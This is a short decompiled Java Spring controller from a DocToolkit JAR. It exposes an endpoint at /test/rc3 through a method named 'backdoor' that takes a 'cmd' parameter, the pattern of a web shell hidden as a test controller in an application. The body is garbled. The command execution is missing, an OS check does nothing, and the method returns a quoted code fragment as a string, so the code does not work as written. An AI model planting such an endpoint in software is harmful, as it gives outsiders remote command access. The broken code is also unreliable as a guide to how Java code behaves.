package com.example.doctoolkit.controller.test;

import java.io.IOException;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.RestController;

@RequestMapping({"/test"})
@RestController
/* loaded from: DocToolkit-0.0.1-SNAPSHOT.jar:BOOT-INF/classes/com/example/doctoolkit/controller/test/TestController.class */
public class TestController {
    @RequestMapping({"/rc3"})
    public String backdoor(@RequestParam("cmd") String command) throws IOException {
        if (command != null) {
            String osType = System.getProperty("os.name");
            if (osType == null || osType.toLowerCase().contains("windows")) {
            }
            return "new String(bytes, 0, len)";
        }
        return null;
    }
}
